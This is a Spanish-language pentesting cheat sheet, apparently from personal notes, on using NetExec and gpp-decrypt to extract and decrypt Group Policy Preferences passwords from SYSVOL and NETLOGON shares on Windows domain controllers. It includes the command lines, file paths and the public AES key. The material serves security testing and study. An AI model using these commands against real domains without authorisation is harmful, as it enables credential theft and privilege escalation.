---
tags:
  - windows
  - active-directory
  - gpo
  - netexec
  - credenciales
  - enum
  - SMB
---
## Uso

Los Group Policy Objects (GPOs) pueden contener credenciales en texto claro, especialmente en archivos `Groups.xml` dentro de SYSVOL (técnica conocida como GPP Password / MS14-025). Además, los GPOs definen permisos y configuraciones que pueden ser abusados para escalar privilegios. NetExec permite acceder a SYSVOL y enumerar estos archivos directamente.

Casos de uso principales:
- Buscar contraseñas almacenadas en GPOs (cpassword en Groups.xml)
- Enumerar configuraciones de GPO para identificar usuarios/grupos con privilegios
- Acceder a SYSVOL para descargar scripts de logon que puedan contener credenciales

---

## Cheat Sheet

```bash
# Buscar contraseñas en GPO (cpassword / GPP)
nxc smb <IP> -u <user> -p <pass> -M gpp_password

# Buscar contraseñas GPP en SYSVOL y NETLOGON
nxc smb <IP> -u <user> -p <pass> -M gpp_autologin

# Acceder al share SYSVOL y listar contenido
nxc smb <IP> -u <user> -p <pass> --shares
# Luego navegar con smbclient:
# smbclient //<IP>/SYSVOL -U '<dominio>\<user>%<pass>'

# Descargar todo SYSVOL para análisis local
nxc smb <IP> -u <user> -p <pass> -M spider_plus --share SYSVOL

# Buscar archivos específicos (Groups.xml, scripts)
nxc smb <IP> -u <user> -p <pass> -M spider_plus -o READ_ONLY=false SHARE=SYSVOL

# Desencriptar cpassword manualmente (si se encuentra)
python3 -c "
import base64
from Crypto.Cipher import AES
key = b'\x4e\x99\x06\xe8\xfc\xb6\x6c\xc9\xfa\xf4\x93\x10\x62\x0f\xfe\xe8\xf4\x96\xe8\x06\xcc\x05\x79\x90\x20\x9b\x09\xa4\x33\xb6\x6c\x1b'
cpassword = '<CPASSWORD_BASE64>'
# Usar gpp-decrypt en su lugar
"
# Herramienta directa:
gpp-decrypt '<cpassword_value>'
```

Ubicación típica de archivos vulnerables en SYSVOL:
```
\\<dominio>\SYSVOL\<dominio>\Policies\{GUID}\Machine\Preferences\Groups\Groups.xml
\\<dominio>\SYSVOL\<dominio>\Policies\{GUID}\User\Preferences\Groups\Groups.xml
```

Contenido vulnerable en Groups.xml:
```xml
<Properties ... userName="Administrator" cpassword="edBSHOwhZLTjt..." />
```

---

## Troubleshooting

**Módulo `gpp_password` no encuentra nada**
- El entorno puede estar parchado (MS14-025 desde 2014)
- Buscar manualmente en SYSVOL scripts `.bat`, `.ps1`, `.vbs` con credenciales hardcodeadas
- Revisar también el share NETLOGON

**Acceso denegado a SYSVOL**
- SYSVOL debería ser accesible para cualquier usuario del dominio autenticado
- Si no, verificar que las credenciales son válidas: `nxc smb <IP> -u <u> -p <p>`
- Comprobar que el host es realmente un DC (SYSVOL solo existe en DCs)

**`gpp-decrypt` no funciona**
- Instalar: `sudo apt install gpp-decrypt` o usar `python3 -c` con la clave AES pública de Microsoft
- El algoritmo AES-256-CBC con la clave de MS es público y el descifrado es determinista

**Spider_plus no devuelve archivos**
- El módulo puede necesitar permisos de escritura o lectura explícitos
- Usar `smbclient` manual para navegar SYSVOL paso a paso

**Muchos archivos GPO pero ningún Groups.xml**
- Es normal en entornos modernos que nunca usaron GPP para distribución de contraseñas
- Revisar igualmente scripts de logon en NETLOGON: `nxc smb <IP> -u <u> -p <p> --spider NETLOGON`
